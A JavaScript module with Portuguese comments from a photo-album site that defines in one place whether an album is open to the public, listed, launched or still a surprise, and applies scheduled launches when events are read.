// "O público pode ver este álbum?" — UMA definição para o site inteiro (v3.8.8)
// ---------------------------------------------------------------------------
// Era uma regra escrita em vários lugares, e eles discordavam: a raiz do
// domínio do álbum olhava "visível E fora do Em breve"; a galeria, só o "Em
// breve"; a home e o /api/recentes, só o "visível". Um álbum com domínio
// próprio marcado como oculto, mas com "Em breve" desmarcado, mostrava "em
// breve" na raiz e abria inteiro em /galeria/<slug>; visível e "Em breve",
// tinha o título na home. Agora as quatro perguntas abaixo saem daqui, e
// nenhuma rota decide acesso lendo `comingSoon` ou `visible` por conta própria:
//
//   albumAbertoAoPublico  as FOTOS abrem para quem não é dono nem tem a prévia?
//   albumListado          o álbum aparece nas listas (home, /api/recentes)?
//   albumLancado          aberto E listado (sitemaps, destaque, busca)
//   albumSurpresa         domínio próprio ainda fechado: nem o título aparece
//
// Projeto comum: "Em breve" fecha as fotos, e "oculto" só tira das listas —
// segue abrindo por link direto (é o que mantém a prévia enviada a um cliente).
// Álbum com domínio próprio (DOMINIOS_DE_ALBUM): oculto TAMBÉM é fechado. Ele
// não tem "prévia por link"; antes do lançamento é surpresa, e quem o vê é o
// dono, a editora e quem tem a senha da prévia.
/** @param {string | undefined} slug */
function temDominioProprio(slug) {
  return Object.values(DOMINIOS_DE_ALBUM).some(a => a.slug === slug);
}

/** @param {Evento | undefined | null} e */
export function albumAbertoAoPublico(e) {
  if (!e || e.comingSoon) return false;
  // O evento só para aprovados (v6.3.0) nunca abre ao público: com isso fecham
  // sozinhos a galeria, as fotos, os downloads, os buscadores, os sitemaps, o
  // IndexNow e o destaque. Quem entra (o aprovado, com o cookie) é decidido em
  // podeVerGaleria, em src/galeria-acesso.js.
  if (e.accessType === 'aprovacao') return false;
  return e.visible !== false || !temDominioProprio(e.slug);
}

// Um álbum está LANÇADO quando o público pode abri-lo E ele está nas listas:
// visível e fora do "Em breve". Antes disso, o domínio do álbum mostra "em
// breve", o destaque do site não aparece e só o dono (logado) vê a galeria e
// testa a busca pelo rosto. Lançar é desmarcar "Em breve" e marcar "Visível".
/** @param {Evento | undefined | null} e */
export function albumLancado(e) {
  return albumAbertoAoPublico(e) && /** @type {Evento} */ (e).visible !== false;
}

// Álbum com domínio próprio (DOMINIOS_DE_ALBUM) ainda não lançado (v3.5): é
// surpresa. Nem a página do projeto (/<slug>) existe para o público — só o
// dono, logado, a vê. Os outros projetos "Em breve" seguem como sempre.
/** @param {Evento | undefined | null} e */
export function albumSurpresa(e) {
  return !!e && temDominioProprio(e.slug) && !albumAbertoAoPublico(e);
}

// Aparece nas listas públicas (a home e o /api/recentes)? Visível e não é
// surpresa. Um projeto comum em "Em breve" segue listado: o cartão "Em breve"
// é o aviso de que as fotos estão chegando.
/** @param {Evento | undefined | null} e */
export function albumListado(e) {
  // O evento só para aprovados não vai para a home nem para o /api/recentes:
  // ele aparece no álbum dele, como um cartão com cadeado (src/ui/album.js).
  return !!e && e.visible !== false && !albumSurpresa(e) && e.accessType !== 'aprovacao';
}

// Lançamento marcado (v3.5): o painel grava `lancarEm` (ISO, UTC). Chegada a
// hora, o projeto passa a valer como lançado — fora do "Em breve", visível e
// fixado — em TODO o site ao mesmo tempo, porque a troca acontece aqui, na
// leitura (getEvents), e não numa tarefa agendada que poderia atrasar ou
// falhar. A próxima gravação pelo painel torna a troca permanente (o objeto
// derivado já vem sem `lancarEm`). Sem lançamento vencido, devolve a MESMA
// lista (nenhuma cópia por visita).
/** @param {Evento} e @param {number} agora */
function lancamentoVenceu(e, agora) {
  if (!e || typeof e.lancarEm !== 'string' || !e.lancarEm) return false;
  const t = Date.parse(e.lancarEm);
  return Number.isFinite(t) && t <= agora;
}
/**
 * @param {Evento[]} eventos
 * @param {number} [agora]
 * @returns {Evento[]}
 */
export function comLancamentos(eventos, agora = Date.now()) {
  if (!Array.isArray(eventos) || !eventos.some(e => lancamentoVenceu(e, agora))) return eventos;
  return eventos.map(e => (lancamentoVenceu(e, agora)
    ? { ...e, comingSoon: false, visible: true, pinned: true, lancarEm: '', lancarContagem: false }
    : e));
}

